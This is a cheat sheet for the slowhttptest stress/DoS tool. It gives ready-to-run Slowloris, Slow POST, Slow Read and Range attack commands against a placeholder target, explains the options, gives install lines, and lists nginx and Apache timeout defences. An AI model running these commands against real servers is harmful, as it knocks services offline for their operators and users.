# Introduction

+ slowhttptest is a stress / DoS test tool implementing Slowloris, Slow HTTP POST, Slow Read, and Range attacks.
+ Holds HTTP connections open slowly, exhausting server worker pools/socket limits.
+ Well-maintained C++ tool with clear live statistics on connected sockets and response codes.
+ Slowloris → stuck headers; Slow POST → hung bodies; Slow Read → stalled downloads.

# Commands

1. **Slowloris attack (header-drip stress test):**
```bash
$ slowhttptest -c 1000 -H -i 10 -u http://target -r 200
```
+ `-H` spoof keepalive headers, `-i 10` 10-second header interval, `-r 200` connections/sec.

2. **Slow POST (body-drip stress test):**
```bash
$ slowhttptest -c 1000 -B -u http://target/upload -i 10 -r 200
```

3. **Slow Read (stall on download/read):**
```bash
$ slowhttptest -c 500 -R -u http://target -k 5 -r 200
```

4. **Range attack (Apache Rangeflood):**
```bash
$ slowhttptest -c 1000 -X -u http://target -r 200
```

5. **Slowloris with a specific HTTP verb and duration:**
```bash
$ slowhttptest -c 1000 -H -g -o log.html -u http://target -t GET -i 10 -l 600
```

## Options

+ `-c N` — number of connections.
+ `-H` / `-B` / `-R` / `-X` — attack mode: slowloris / slow POST / slow read / Range.
+ `-i secs` — interval between data sends.
+ `-u URL` — target URL.
+ `-r rate` — connection rate per second.
+ `-g` — produce full stats generation.
+ `-o file` — HTML/CSV output file.
+ `-l secs` — test duration.
+ `-t verb` — HTTP verb (GET/POST).

## Notes

+ Best defence: set `client_header_timeout`/`client_body_timeout` low in nginx, use mod_reqtimeout, or put a CDN in front.
+ Report success/failure — slowhttptest prints "server stop accepting connections" when effective.
+ On Kali: `apt install slowhttptest`.
+ On Arch: `yay -S slowhttptest` (AUR).
+ Requires the target to allow keepalive and not have aggressive header timeouts.
